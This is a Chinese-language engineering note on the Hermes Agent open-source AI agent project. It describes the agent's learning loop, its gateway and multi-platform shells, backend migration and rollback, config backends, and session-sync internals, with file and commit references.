# Hermes Agent

| 源仓库 | [NousResearch/hermes-agent](https://github.com/NousResearch/hermes-agent) |
|---|---|
| 协议 | MIT |
| 主语言 | Python（桌面端与终端界面为 TypeScript） |
| 笔记基准 | commit `f40cda1702`（2026-12-16） |

Hermes Agent 是 [Nous Research](https://nousresearch.com) 开源的个人 AI 智能体（agent，能自主调用工具、多步干活的 AI 程序），主体用 Python 写成，桌面端和终端界面用 TypeScript，MIT 协议。规模不小：约 1.06 万个 Python 文件（其中 tests/ 下约 7500 个），测试约 3.9 万条。

它最核心的卖点是内置了一条学习路径：干活、复盘、把经验保存成记忆和技能文件，下次遇到类似任务直接复用。官方把这条路径叫 learning loop（学习循环），是它和普通助手拉开差距的地方。

同一个核心可以跑在四种外壳里：命令行（CLI）、Ink（用 React 写终端界面的库）终端界面、Electron（用网页技术打包桌面应用的框架）桌面应用，以及一个常驻的 gateway（网关，负责接通聊天平台的程序），通过 Telegram、Discord、Slack、WhatsApp、Signal、微信、QQ 等约 20 个平台跟它对话，而它本人在云服务器上干活。

模型随便换：Nous Portal、OpenRouter、OpenAI、Anthropic、DeepSeek、自己搭的端点、AWS Bedrock 都行，一条 `hermes model` 命令切换，不被任何一家锁死。技能格式兼容 agentskills.io 开放标准；它还能批量生成对话轨迹（trajectory，一次完整任务的全部消息记录）并压缩，用来训练下一代工具调用模型，所以也有研究用途。

它的性格写在一个叫 SOUL.md 的人设文件里，核心是"直截了当"：回复长度跟问题的分量对等，一句话的问题答一句，做完的活只报改了什么、验证了什么、还剩什么，不铺垫不客套。这个文件本身也是"怎么给 agent 定性格"的一个好范本。

这份笔记按问题组织，不按 Hermes 的开发时间线：每个问题讲清它现在是怎么解的、为什么这么解、代价是什么。讲法上，每个特性都把"一次请求、一次复盘、一次到点任务"从头走到尾。项目演进过程放在文末修订记录里。笔记起于 commit `0f02b4d434`（2026-09-21），跟进到 commit `f40cda1702`（2026-12-16）。

## 它要解决什么问题

普通 AI 助手有四个通病，Hermes 逐一对着下药。

**一是用一次忘一次。** 每个会话都是全新的开始，你的偏好、项目背景、上次踩过的坑全部清零。Hermes 用三样东西对抗遗忘：记忆（MEMORY.md 和 USER.md 两个文件，跨会话保留关于你和环境的事实）、技能（skill，一类任务的做法说明书）、对自己历史对话的全文搜索。三者合起来，"干活、复盘、把经验写下来、下次干得更好"这个循环能自动转起来。

**二是绑平台、绑模型。** 很多助手只活在你笔记本的一个终端里。Hermes 的核心和界面分离：AI 在 5 美元的云服务器上干活，你从 Telegram 跟它说话；模型走目录加插件，随时切换。

**三是不能无人值守。** 定时任务要么靠外部 crontab 拼脚本，要么干脆没有。Hermes 内置 cron 调度器（cron 是"定时执行"的通用叫法），用自然语言就能约定"每天早上九点给我发报告"，结果直接推送到你聊天的地方。

**四是任务只能串行。** Hermes 可以生成隔离的 subagent（带着独立上下文干活的下属 AI）并行开工，还能把多步骤 pipeline（固定流程的自动化链）写成脚本一次执行完毕，省掉每一步都要占用对话上下文的开销。

四个通病之外，还有一组由"常驻云上"这个选择自己带来的问题：网关进程是那个长期在线、代你在云上执行任务的程序，它启动时要恢复本地会话，升级时要接手旧后端占着的端口，运行时要向部署方报告自己活着。这一章余下的部分记录这组网关运维机制的现状。

**网关的本地启动恢复不占用事件循环。** 启动时的会话恢复曾把 asyncio 的事件循环阻塞到关机看门狗判定失活、以 75 退出（`gateway/run_runtime.py:710`），现在 `recover_profile_native_sessions` 的准入扫描、路由列表与每条路由的 `logical_owner` 走查放到工作线程，调度部分留在所有者循环上（commit id: 6ef684、255fba1985、0f21d45899、9e010d33b4、5cd9ce751b）。原生验证、活动会话发布与任务创建放回 `owner_scope`，恢复出的 authority 作用域优先于调用方当前服务的 profile，只有绑定扫描离开循环。`gateway/session_local_startup.py` 承担工作线程侧的读取：收据、血缘、策略读取与路由快照在工作线程完成，发布留在所有者循环（`:13` 的重试阶梯、`:21` 的 `_prepare`、`:167` 的 `recover_local_sessions_async`）。发布被拒绝时按 0、0.5、2、5 秒阶梯重新准备，5 秒间隔重复，第四次拒绝后只警告一次且永不放弃，避免排队的本地输入被搁置；停止或作废在每次准备前检查。从未挂载本地收据的 authority 存储允许惰性创建适配器表，启动仍能检查适配器所有权。

**高负载下的事件循环卸载随后扩了一整轮**（commit id: e53ce7、bde682、4bbfe8、4f90e9、8ec59c、782232、a34221、e8f10e、86621e、079ec7、8115d0、110f83、9cbbbf、ce9d91、831e90、04fb5c、9414f7、a33ada、4dbddb、ca0a67、e7f1c3、ce40b3、438501、f98eb8、013de7、c3e2ce、e84247、642bb1、bf5aa0、326bc6、803a49、e4b175、3ca27c、ec3481、d76dc0、83d253）。原则与启动恢复相同——SQLite 读取与文件读取不占事件循环：worker 请求的认领与验证、worker 子请求与委托请求的同类步骤、`SessionAuthority.receipt` 与 `cancel` 的数据库读全部移进 `asyncio.to_thread`；每个 await 之后必须重新 `require_serving(authority)`，防止已退休的 authority 接受写入；receipt 与取消结算在等待期间若会话因空闲被退休，自动把会话恢复回来（避免 KeyError 500）。profile 作用域的 `.env`、`config.yaml` 与终端策略读取也移进工作线程；`AuthorityConnection.close()` 先同步取消一次性回调、对空连接直接释放，对非空连接用 `asyncio.shield` 保护清理任务完成——关闭路径被取消时 detach 仍走完。高频元数据写入不再持全量保存的锁：终端 cwd、房间静默决策、Slack 线程状态在锁内改内存、解锁后单行 SQLite upsert（`gateway/session_lifecycle.py:174`、`gateway/session.py:1166`），`sessions.json` 镜像在下一次全量保存时追平。关机时写 `pending_messages/` 排队文件不再做任何数据库查询，只附带来源字典；启动恢复先查记录的槽键，明确未命中才从来源补算存储键，查询报错则保留文件供下次启动重试（`gateway/shutdown_flush.py:339-371`）。同 home 的前任网关持锁（监督器重启的过渡期）从退出码 78 降级为可重试的警告——路径解析不出时按外来锁处理；控制 socket 在无法收紧权限的文件系统上自动换私有目录加指针文件，指针无效时仍返回直连路径以兼容旧版网关（`gateway/control_socket.py:126`）。延迟关键的存储路径改走存储自己的线程池（commit id: 5445c53191d、5bbe43864e0、76db040a9b1、a4293ac01cc、dce5bef9bab）：会话附着、准入读取与取消、FIFO 认领、启动恢复与 worker 认领/校验/持久化此前也走 `asyncio.to_thread`——MCP 重扫、媒体暂存、配置与模型发现、shell/git 工作共用这一个池，池被占满时它们互相拖住；现在这些动词改走 SQLite store 自己的执行器（`store.aio` 已在用的那个），单动词经 `store.aio.<repo>.<verb>`、多动词步骤经新的 `store.aio.call`，网络、媒体、MCP 与托管房间的工作留在原池。tracked_write 认领与 `_DrainedAwaitableStore.call` 的转发补进同一池，无人值守的媒体清理移出 store 池。

**worker 的消息写入层从"一次失败即死"改成分层恢复**（commit id: e7e986、d16bb9、751f6b、2e9be9、86a6ae、cf277c、6d13e8、2a6280、8088d6、6cf9be、5531d9）。此前两类失败会让一个 worker 永久不可用：事件循环守卫的一次拒绝（`WorkerRPCRefused`）把失败标志设成终态，之后的租约续期、消息写入全部失败；网关主循环在内存压力下短暂卡顿触发一次 receipt 超时，也让运行被结算成未知。现在失败分两层：明确拒绝（owner 标记不可用等）立即终止；发送前不可达（超时、连接断开、文件丢失）在 180 秒窗口内（`agent/runtime_session_store.py:28` 的 `RECEIPT_RECOVERY_S`）重连重发——owner 端对同一 `(scope, sequence, payload)` 的重发是幂等的，重发安全。为不让最后一次尝试大幅越过窗口，只有剩余时间不小于本次已观测到的最长无应答耗时时才发起下一次尝试；被拒失败的下一次写入自动重试挂起的日志条目自愈，其余终态错误继续粘滞。被中断的回复也有了统一的结束标记：局部回复、工具后停止的收尾行、防复读占位行都写入 `finish_reason="interrupted"`（`agent/turn_api_call.py:207-212`、`agent/message_sanitization.py:305-320`），REST API、会话生命周期分类器与 cron 完成状态的登记不再把中断误判成正常完成；发往模型服务商时这个标记被剥掉，不影响缓存前缀。

**旧后端迁到网关自带的 Webapp 有一套可回滚的三段式流程。** 背景是历史遗留：`hermes dashboard` 与 `hermes serve` 各自起一个后端进程，同一个 profile 可能被其中一个占着端口；迁移的目标是让网关自己的 Webapp 接手，监听地址不变。流程分计划、应用、回滚三段，计划只读（`hermes_cli/gateway_migrate_backends_plan.py:883` 的 `build_plan`）：判定运行中的回合、地址、Webapp 绑定、停止 unit 的环境与 `config.yaml` 能否解析，并把 Nix、s6、容器、systemd 系统级 unit、无服务管理器、Windows 这些无法自动驱动的 supervisor 归为"打印手工步骤"（`:30` 的对照表）。应用器把八个步骤 `preflight → manifest → webapp_bundle → write_config → gateway_service → stop_old_backend → start_gateway → verify` 逐步写进清单文件 `backend_migration.json`，清单与备份从创建起就是 0600 并 fsync（`hermes_cli/gateway_migrate_backends_apply.py:210` 的 `new_manifest`、`:333` 的 `_apply_steps`）；失败只回滚日志里进入过的步骤（`:934` 的 `rollback`），中途被终止的运行由下一次运行回滚而不是继续执行（`:1052` 的 `recover_interrupted`）。退出码承载语义：0 成功、2 用法错误、3 被阻断、4 已回滚、5 回滚不完整、6 不可自动驱动、7 detach 未确认、8 计划已变（`gateway_migrate_backends_plan.py:21`）。

三条约束贯穿整条流程。其一，**回滚不盲写备份**：每个文件记录写入时的摘要，恢复时先比对，只有文件仍与备份字节一致才写回，迁移之后用户对 `config.yaml` 与 `.env` 的编辑不会被覆盖（`gateway_migrate_backends_apply.py:511` 的 `_file_digest`、`:967` 的 detach 拒绝）。其二，**停止旧后端前重新证明前提**：用进程号与启动时间复核、按预检同一套判定重查回合活动，预检之后新起的回合会被抓住并终止迁移（commit id: dea352、2773076f9c、b809735bd1）。其三，**未知一律阻断**：回合活动读不到按 unknown 处理、不当作空闲（commit id: 1e02c6、5d6216ca93），迁移记录存在但状态字段无法识别时拒绝而不覆盖（commit id: d90ea1）。

命令行里的凭证也要脱敏：计划打印的每条步骤都指明自己的 profile 与 home，URL 查询参数里的凭证、`python -c` 的内联源码、`pythonw` 的短选项组合都替换掉（`:282` 的 `redacted_argv`，commit id: 9031d8、7af7b57688、887f6daf08、f12fc78ca1）。仪表盘侧有对应的四条路由（`POST` 计划、应用、回滚与状态查询，`hermes_cli/web_routers/backend_migration.py:567` 起）：应用与回滚以 detach 到独立 unit 的方式启动——发起请求的进程可能正是即将被停掉的旧 dashboard，请求进程退出不能带走迁移；第二次点击返回 409，计划变化时返回 `plan_changed`。

Web 端的 "Move to a single Hermes" 卡片（`web/src/components/BackendMigrationCard.tsx:51`）只识别引擎给出的几类阻断并替换结尾的补救句，其他阻断原样透传，代价是卡片与引擎文案耦合。`hermes update` 也认这份清单：迁移已废弃的旧后端不再被重启（`hermes_cli/backend_migration_marker.py:24` 的 `backend_retired_by_migration`），更新结束时若仍发现旧后端就打印一行 dry-run 命令，扫描带 5 秒总时限且只在更新自己的库存已经看到候选时进行（`hermes_cli/update_backend_notice.py:25`、`:74`）。

迁移的接管范围覆盖两类曾被当成阻塞的情形（commit id: 1fd0f7）：home 的网关在服务之外运行（仪表盘聊天窗口启动的那个），算"可被同意覆盖的阻塞"——带强制中断标记（即移动确认）时在旧后端之后停止它、由网关服务接管，检查之后才启动的会持有停止、不需要同意；本 home 的用户级 `hermes.service` 被网关服务替换，它自己的环境设置行与单元文件副本私有保存，回滚或恢复时按原来的启用与运行状态放回——登录信息在 home 里，没有平台需要重新登录；系统级或服务其他 home 的单元仍然阻塞。计划里新增"可强制"与"将接管"两份清单，确认框列出会被停止或替换的对象（`hermes_cli/gateway_migrate_backends_plan.py:60-157`）。两处细节跟着这套接管语义走：读取旧单元的环境用 `systemctl show` 解析后的结果，逐行读 `systemctl cat` 会丢掉续行赋值、也会忽略重置（commit id: 36983e）；说明符展开后含字面百分号的路径要加倍百分号，否则网关加载不到该文件（commit id: 0496f6）。在前台运行于正被替换的旧单元里的迁移会把自己停掉，按"运行在旧单元内"拒绝并指向 detach 方式。

**网关的状态上报是一条独立通道。** 启动环境带 `GATEWAY_STATUS_REPORT_URL` 时，网关约每两分钟向它 POST 一份状态，自挂起之前再发一次 goodbye（`gateway/status_report/reporter.py:75` 的 `run`、`:150` 的 goodbye）；URL 里的 `t` 查询参数移进 `Authorization: Bearer`，请求体是 contract v1，只含版本、类型、序号、boot id 与状态，状态字段走允许列表（`gateway/status_report/payload.py:20`、`:56`，commit id: fb8854）。接收方可以用 `Report-Interval` 设间隔，限制在 60 到 600 秒（commit id: c31f28）。只有默认 profile 的网关发送，机器本地锁选出唯一的发送者（`reporter.py:205` 的 `_become_sender`）——因此发送者的全部纪律都在锁的归属上：每次上报前确认锁、被取消时归还锁、goodbye 之后一分钟必发一次 beat、准备期间被 goodbye 越过的 beat 直接丢弃、超过安静分钟仍未发出的 goodbye 不再发送。部署标记 URL 会从所有非网关子进程的环境里剥掉、网关重启时再放回，目标 profile 自己的 sleep URL 保留（commit id: 531f95、14b2ddbb5f）。

**dashboard 的 Basic 认证与状态检查也是完整命令。** `hermes dashboard password` 把用户名与 scrypt 哈希写进 `config.yaml` 的 `dashboard.basic_auth`，缺签名密钥时补一个；密码只从 TTY 隐藏提示或 `--password-stdin` 读取，从不走命令行参数、也不打印（`hermes_cli/dashboard_password.py:42` 的 `store_basic_auth`、`:81`、`:97`，commit id: e1e1a5）。难点在"最终谁生效"：`config.yaml` 只是一个层，`HERMES_DASHBOARD_BASIC_AUTH_*` 在它之上，管理员 `.env` 又在最后覆盖。命令因此按加载器的解析、插值与优先级判断，修改会被受管配置或检出目录的 `.env` 覆盖时直接拒绝（commit id: 62700e、a361215d8e、b3d7b7348f）；Windows 上按任意大小写查找覆盖键改为遇到另一种拼写就拒绝并报出文件、行号与拼写，因为大小写不敏感匹配会改变读取行的语义（commit id: 5dacbe 先行、e39c86af8e 回退、c6c2969af2 定形）。`hermes dashboard --status` 回答"端口归谁"：本 home 的网关占用请求端口时报出该网关，只有 `ready` 状态的网关算持有者——draining 或等待重启的网关保持退出码 75，避免服务管理器的 `RestartPreventExitStatus=78` 让 unit 永久停止重试（`hermes_cli/main_dashboard.py:588`、`gateway/restart.py:13`，commit id: 4ace65、f14e36c240）；归属判定用 `getpeername()` 返回的真实 peer 地址，避开 `--host ip6-localhost` 这类拼写偏差（commit id: 572e4a）。

**Webapp 与桌面端的日常体验补了两块基础。** 会话列表的增量同步不再靠整页刷新（commit id: a8215d9a75 等）：每个 profile 的变更通知有了归属与单调序号（`gateway/change_notice_log.py:1` 起的模块注释——空闲观察只做 stat 级检查，只有会话投影真的移动时才读投影指纹、与上次广播的快照比对、按 profile 分配递增序号；投影不可读、批量变化超过 64 行、库存超过 1 万行等情况干净回退为整表刷新，已广播的序号基线在重放周期内保留，回来的 profile 不会把序号重置回 1 让在线客户端错过），桌面端的会话侧栏据此只刷新有变化的行。旧消息的翻页也从偏移分页换成游标分页（before_cursor / has_more / next_cursor，`gateway/transcript_paging.py:239`），持久层、FastAPI 与 APIServer 的消息端点都支持，压缩多段历史的连续性与老网关的偏移回退保留——偏移分页在翻页中途有新消息写入时会重复或漏行，游标锚定在消息本身上就没有这个问题。浏览器通知则终于穿过了移动浏览器的限制（commit id: 1f016d1856）：Chrome for Android 等移动浏览器直接拒绝 `new Notification()`（要求走 ServiceWorkerRegistration.showNotification），Webapp 的权限明明显示已允许、通知却一条不出，审批请求与回合完成提醒全部哑掉。现在权限授予后在基路径注册一个只管通知的 Service Worker（`notification-worker.js`，免登录可取且强制不缓存，`hermes_cli/web_server_static_assets.py:21-24`），通知经它的注册接口显示、点击把会话 id 送回最近使用的标签页并聚焦；worker 刻意没有 fetch 处理器、不缓存任何页面——更新之后永远不会把旧渲染层留在半路。桌面端的设置页随后铺开一轮易用性改造（commit id: d1b80ca073 等 12 处）：长设置页与 rail 菜单有了搜索（⌘F 可用），搜索命中自动展开折叠的设置卡，深链接高亮等挂载晚的行出现后再落点。

超大会话库存的增量同步随后不再整体放弃（commit id: 78f75628b63、017e6b9d58a、396cb1799af、6f223058af7）。超过一万行的 profile 此前让变更观察器放弃指纹——每条会话更新（每条流式消息）都以整表刷新加树变更发出，任何一个聊天活跃时，每台连着的桌面端约每两秒重载一次完整会话列表。现在观察器追踪最近活跃的一万行窗口（沿活动索引只读窗口并指纹），窗口内照常差分；离开窗口的行在同一快照里按主键复查——真的删除才报删除，指纹移动才报变更。旧会话（窗口之外）的写也不丢（commit id: 017e6b9d58a）：revision 触发器同时把每次 bump 触及的会话记进变更日志（最新 4096 条），观察器在同一次快照里记下 revision、按日志逐行命名窗口外的变更，日志覆盖不全（被修剪或旧构建没写日志）时照旧整表刷新——1.05 万行的库上 60 次追加做到零整表刷新。两处判据不足的情形显式回退整表刷新（commit id: 396cb1799af、6f223058af7）：进出溢出边界的通知（删掉唯一未追踪行时两侧指纹相同、此前通知被整个丢掉），revision 触发器缺失的库（空日志间隙被当成完整、旧聊天的删除永远不报——journal revision 现在要求日志表与三个触发器在同一读快照里齐备）。

Quick Entry（桌面端随提示一起发图的快捷入口）随后学会了带上别的应用窗口（commit id: ea9f8cf79ba）：新增 Window 按钮，按标题或应用搜索打开中的窗口、选中一枚可移除的预览芯片，随提示发给最前面的聊天。窗口列表与截图只为 Quick Entry 自己的渲染器服务，图片藏在一次性的属主绑定句柄后面、提交时才解析；主渲染器把它作为该条提示的显式图片附件发送，主输入框自己的芯片不会被顺带卷进来；列出之后窗口被关掉，截图如实失败。X11 下这套选择各自立稳：窗口按自己的 id 枚举、选择绑定窗口管理器的帧（commit id: 2b906892484、6876e390985），没有独立帧的窗口截图被扣住（commit id: 105e7b16e68），附着前重新验证窗口身份并把附件隔离（commit id: 9c8e8f39e55），一次被隐藏的拒绝在下一次召唤时恢复（commit id: 421a1bce4a4）。报告预览与导出也铺开：预览上限从 512 KB 提到 8 MB、Preview anyway 加载完整文件、远程 HTML 工件允许到 64 MB（commit id: 947f18b315a）；远程 HTML 的内嵌 JavaScript 跑在隔离的预览里（commit id: d7021499fae）；刷新失败保留最后一份完整预览、大报告保留 Source 与 Preview 两个页签（commit id: 44ac380e290、fa795989a83）。Markdown 预览加了 Export 菜单（commit id: 0b5b4f1ce24），导出经网关执行、在写出它的会话与网关上打开并显示（commit id: 90e47f0fa5d、bdb2c5bf01c），每个文件走保存路由的写规则（commit id: baaaee34bbc）。

侧栏背后的 git 检测与项目树扫描也磨了一轮性能（commit id: 4edc59f3653、aaed27ba5bc、8a9181b06e5、8daccce9bb0、fa98708047c）。warm_roots 此前每次调用建一个临时线程池（至多八线程）、逐个路径提交任务，才开始查根缓存——已经解析过的路径照付线程启动与排队开销；现在单次持锁遍历先丢弃已定结果，未命中的才进一个跨调用共享的有界池（全暖调用从约 20 个任务降到零）。项目树构建在单次构建内复用文件夹查询：每路径一次解析、无项目时跳过属主推断、重复根与泳道各归一化一次——150 行 15 文件夹的检测从 330 次解析调用降到 15 次、495 次路径归一化降到 75 次。饱和主机上的调度也分层：专用项目树池与 git 检测池的工作线程在 Linux 上以 nice 10 启动（只降不升），收消息的线程、共享 worker 与变更监视器保持原优先级；全缓存扫描的批量路径不再有固定的线程池等待，一次释放 GIL 让别的 Python 线程有机会运行——三向对比里 ping p95 从 12.55 毫秒降到 9.70 毫秒，树吞吐反而高于基线。fork 出的子进程重建检测池与缓存（fork 之后只有发起线程存活，继承的池会让子进程永远等待不存在的 worker）。

## 仓库地图

先给一张地图。仓库根目录按子系统分家，每个子系统一个目录，各自带一份 AGENTS.md 说明这一片的规矩：

| 位置 | 干什么 |
|---|---|
| `run_agent.py` | AIAgent 类的入口文件。对话回合逻辑在 `agent/` 目录 |
| `agent/` | 回合循环的各个阶段（`turn_*.py` 系列）、记忆、技能、压缩、提示词组装、各家模型适配器 |
| `cli.py` + `hermes_cli/` | 命令行入口和全部子命令：配置、模型、插件、profile、更新器 |
| `gateway/` | 网关；`platforms/` 下每个聊天平台一个适配器，新增平台有分步指南 |
| `tools/` | 所有工具的实现，启动时自动发现注册；`environments/` 下是七种终端执行环境 |
| `persistence/`（core 接口 + sqlite 后端） | 会话存储层：后端无关的存储接口（记录、错误类型、profile 作用域，约 1250 行）加 SQLite 后端（`state.db`、全文搜索、锁、消息身份、损坏修复）；`hermes_state.py` 只剩兼容转发层 |
| `cron/` | 定时任务的存储与调度 |
| `plugins/`、`skills/`、`optional-skills/` | 插件与技能，能力扩展的主要载体 |
| `evals/` | 离线评估脚本：不联网、不打真靶子，验证关键行为没被改坏 |
| `acp_adapter/` | ACP（Agent Client Protocol，编辑器接 agent 的开放协议）服务器，接 VS Code、Zed、JetBrains 等编辑器 |
| `apps/desktop/`、`ui-tui/`、`tui_gateway/` | 桌面端、终端界面、两者共用的 JSON-RPC（基于 JSON 的一来一回远程调用约定）后端 |
| `website/` | Docusaurus 文档站，`developer-guide/` 下有各子系统的长文 |

代码组织有一条贯穿全仓库的规矩，官方叫 facade + siblings（入口文件 + 兄弟文件）：每个原来几千行的大文件，拆成一个保持原有名字和公开接口的入口文件，加一组同目录、按主题命名的兄弟文件。比如 `hermes_state.py` 是入口，会话搜索在 `hermes_state_fts.py`，锁在 `hermes_state_lockguard.py`。找代码不靠啃入口文件，直接 `grep "def 函数名" 目录/主题_*.py`。这条拆分纪律让一万多个文件没有变成几座巨石。`utils.py` 是最新一个走完这条路的（commit id: a1bbd3）：871 行的文件按主题拆成 `utils/` 包——`files.py`（原子写、临时文件、文件属性与摘要、JSON/YAML 读写）、`urls.py`（base_url 系列）、`env.py`（真值判定、环境变量数字、代理环境），`__init__.py` 重新导出全部公开名，导入方一行不改。

用户数据都在一个叫 HERMES_HOME 的目录里（Linux/macOS 是 `~/.hermes`，Windows 原生安装是 `%LOCALAPPDATA%\hermes`）：

- `config.yaml` 放所有行为设置；`.env` 只放密钥。两者分家是硬规矩，文档里出现"往 .env 塞个开关"会被拒。
- `memories/`、`skills/`、`cron/`、`logs/` 各管各的数据。
- 这个目录可以复制出多份，一份就是一个 profile（配置档，一套独立的"家"：自己的目录、密钥、配置、技能），后面讲多路复用会用到。

地图之外，这一章再讲两组横切机制：配置的读取（每个子系统都要读配置，读法必须统一）与文件缓存的新鲜度判据（凡是缓存文件的进程都要判断"文件变了没有"，判据必须可靠）。

### 配置的读取：一个接入口

配置层要回答的问题是：一个进程服务多个档案、配置层可能换成远端存储时，读写走哪里？答案是一个统一的接入口，配置层换远端存储时，要改的是一个后端，而不是散落在十几个模块里的直接文件读取。接入口由 `hermes_cli/config_backend.py` 定义的 `ConfigBackend` 协议承担（commit id: 871900）：用户配置的每次读写都走 `get_config_backend()` 返回的后端（`config_backend.py:329`），由 `HERMES_CONFIG_BACKEND` 环境变量选择，默认 `file` 即 `FileBackend`（`config_backend.py:176`，本地 config.yaml 的读写）；其他取值对应 `plugins/config_backends/<kind>/` 包，由它的 `get_backend()` 给出实例，未知值直接失败、不静默回退。直接读配置文件的路径也迁移到了接入口的路径级辅助函数上；配置编辑、备份这类依赖"配置是一个真文件"的工具先问后端支不支持文件工具，不支持就跳过写回（commit id: 9909c4）。配套两个 CI（持续集成）检查脚本，拒绝在接入口之外直接读配置。

第二个后端是 `remote`（commit id: 69d037，`plugins/config_backends/remote/`，用户文档 `website/docs/user-guide/remote-config.md`）：每个档案的用户层配置由"配置平面"（config plane，一套集中管理配置的服务）按全局、租户、群组、所有者、agent、档案自身的顺序分层解析后下发，上层可以锁定某个键，agent 改不动锁定的键。它面向成批部署的场景（比如 Hermes Cloud），单机单用户仍用 config.yaml。几条行为与文件后端不同。启动即取、取不到就退出：每个 Hermes 进程（网关、面板、CLI、终端子进程）加载 `.env` 时拉取档案配置，约 30 秒重试后仍连不上或被拒绝就带错误退出，绝不回退到本地文件或默认值——`ConfigBackendUnavailable` 故意继承 `SystemExit`（`config_backend.py:145-148`），因为许多配置读取方会 `except Exception` 后退回默认值，而"用默认值顶替所选后端的配置"正是这里不允许出现的静默失败；启动之后的平面故障只结束一次请求、一次触发或一个回合，不结束进程（commit id: f4c54c）。

没有本地文件也没有本地缓存：config.yaml 不读不写，运行中的进程把最近一次取到的配置留在内存，平面暂时不可达就沿用内存里的、下次轮询再试；轮询间隔 300 秒、下限 30 秒（`plugins/config_backends/remote/backend.py:38-45`），是代码常量而不是环境变量（commit id: f292c4）。写只送差异：`hermes config set`、`/model`、面板等每个写入方只发改动的键，带比较并交换（CAS，写之前核对版本，别人先改了就重读再把自己的改动叠上去）与一次冲突重试，绝不撤销别人的改动；删除键只删档案一级，上层仍设置时上层值继续生效并给出警告。

锁定键拒绝写入并报出锁在哪一级，整份文档保存时锁定键被剔除并列出。密钥不进平面：`api_key` 这类形状的键只接受 `${VAR}` 引用，值放 `.env` 或密钥源。迁移在内存里执行、不写回。平面凭据只来自 `auth.json` 的 Nous 令牌或身份提供方（IdP）的 client credentials 令牌，绝不来自 `secrets:` 源，且只发往配置的 https 源、不跟随重定向，明文 http 只允许回环地址（`plugins/config_backends/remote/destination.py:7`、`:71`，commit id: 558057）；配置 URL 里的 user info 不回显（commit id: 748b71）。

受管的 `/etc/hermes/config.yaml` 在 remote 模式下被忽略、启动时警告；`hermes config edit`、档案克隆与改名、`hermes backup`/`import`、`hermes gateway --config` 这些要碰文件的命令被拒绝。

**config.yaml 读不出来时，有一份"上一个好配置"可用。** 配置文件被撕裂的写入（写到一半断掉的写）、磁盘满、编码错乱弄坏后，此前的读取会静默落到空配置——skills 同步看到"什么都没配置"，顺手把用户的技能配置重写掉。现在 `load_user_config_raw_last_good`（`hermes_cli/config_effective.py:193`）按三级取数：本进程最近一次成功解析的结果 → `backups/config/*.good` 磁盘副本 → 才是空配置，且按文件签名每个坏版本只警告一次，一次撕裂写入不会被当成"什么都没配置"（`config_effective.py:84` 的 `_recover_user_raw`）。配套的写入纪律：空白读取绝不覆盖有内容的 config.yaml，守卫贯穿模型继承、voice 镜像与 writer merge；配置迁移改为先在内存执行完全部步骤、再单次原子写盘（`hermes_cli/config.py:1172` 的 `migrate_config`、`:1822` 的 `atomic_config_write`）；恢复缓存以读前签名作键、全程持 `_CONFIG_LOCK`；非映射的 `agent:` 段忽略而非崩溃；`.env` 的解析收敛到 `hermes_cli/dotenv_parser.py` 单一模块，raw 与 resolved 分离、不再散落各处的 `os.environ` 读写（commit id: 6dde8a83c8、99c36c268d、502df79bf4 等）。迁移的执行模型随后整成声明式（commit id: baefea95948）：迁移步骤此前在执行时往队列里塞不透明的闭包，副作用没法离线检查；现在每步产出冻结、可检视的 MigrationEffect 数据，plan_migrations 成为纯函数——整个迁移梯子可以在内存里试运行、检视、测试，不碰磁盘与输出流，真正执行时逐个幂等应用效果、迁移后的文档一次提交。并发侧立了跨进程锁：版本戳的读取挪进锁内，`_CONFIG_LOCK` 到 config.yaml 与 `.env` 各自的路径写锁顺序固定单向，进程内的保存不会再落进迁移的读写间隙；home 目录不可写时先修复权限再开锁文件。

**导入配置模块没有副作用**（2026-10-31 合并的一组修复）。`import hermes_cli.config` 或 `hermes_cli.auth` 这类导入动作，此前会顺带读配置文件——于是在一个持有配置锁的call stack里首次导入这些模块，就会在锁内触发文件读取，锁序问题（两把锁被不同的调用方按相反的顺序拿，谁也不肯先放，互相等到死）由此而生。现在的纪律是**导入零读取**：提供方环境变量的可选条目改为首次被读时才补算（`hermes_cli/config_defaults_env.py:9`，补算不持锁，并发首读各算各的、结果一致）；提供方注册表改为"首次读取前同步"（`hermes_cli/auth.py:260`，模块导入只装钩子，不碰配置）；插件模块用 PEP 562 的模块级 `__getattr__` 把重依赖推迟到真正访问属性时。连锁的几条间接读取也一并断掉：远端后端把凭据解析挪到抓取锁之外、持锁期间不打日志（`plugins/config_backends/remote/backend.py:58-66`）——日志格式化本身可能反过来要读配置；日志脱敏的格式化器只读预先记录在内存里的策略表（`agent/redact.py:139-159`），不在格式化路径上开配置文件；内置提供方目录的构建不读配置、不执行插件发现（`providers/__init__.py:829`，安全 worker 进程直接返回空目录）。"锁内绝不做可能反过来要锁的事"这条规矩，靠把每一条间接读取都断掉才成立。

读取入口自己也完成了一次统一（commit id: f70e24f07cb）：`hermes_cli/config_store.py:26` 的 `ConfigStore` 把散落顶层的八个读取函数（`load_config`、`read_raw_config`、`load_user_config_effective` 等）收成一个按 home 实例化的类，读取投影由 `ConfigLayer` 参数选择——`RAW`（用户文件原样：无默认值、无 `${VAR}` 展开、无受管覆盖）、`EFFECTIVE`（展开加受管覆盖与模型键规范化、不给默认值）、`MERGED`（默认值加全部展开与覆盖）；读不出、解析失败或非映射文件时的反应由 `OnReadError` 决定——`RECOVER` 走上一份好配置的三级取数，`RAISE` 原样抛出。既有顶层函数保留为薄的兼容外壳委托到这里，新代码直接面向 `ConfigStore`。写入侧随后也收进同类（commit id: 7e31e4c09af）：跨进程文件锁挡住并发写同一份配置，内容无变化的写入直接跳过，`expected_version` 比较再交换（CAS，写入前核对读到的版本号、不等即失败）挡住丢失更新，TUI 的配置读取全量迁到这套入口。

.env 的改写按 shell 的读法解析（commit id: e49fff 起 10处，`hermes_cli/env_loader.py`）。`dashboard password` 移除旧密码行此前按行首前缀匹配——引号包起来的名字（`"DASHBOARD_PASSWORD"=...`）删不掉，文件里留下两份定义，后写的赢，密码改了像没改；现在整行赋值删除、多行值周围的赋值也整行处理。判定一个名字设没设也按词读：引号值后面的 `NAME=` 计为已设置；带引号覆盖的非 UTF-8 .env 在写 config.yaml 之前直接拒绝（commit id: 4c84e7）；用户名模板的判定与清理用同一份名单（commit id: 320191）；首次安装的 .env 模板对照它真正安装的那个网关服务判定（commit id: 7cf1c5）；已停止的 unit 其环境启动器可能设置 home 时拒绝动作（commit id: 23efc4）；后端迁移会改变 .env 登录模板解析结果的也拒绝（commit id: fa9202）；读 systemd 给的环境时应用 unit 的 `UnsetEnvironment=`（commit id: d95b39）。网关服务只捕获自己生成器抛的错误（commit id: e015ff）。

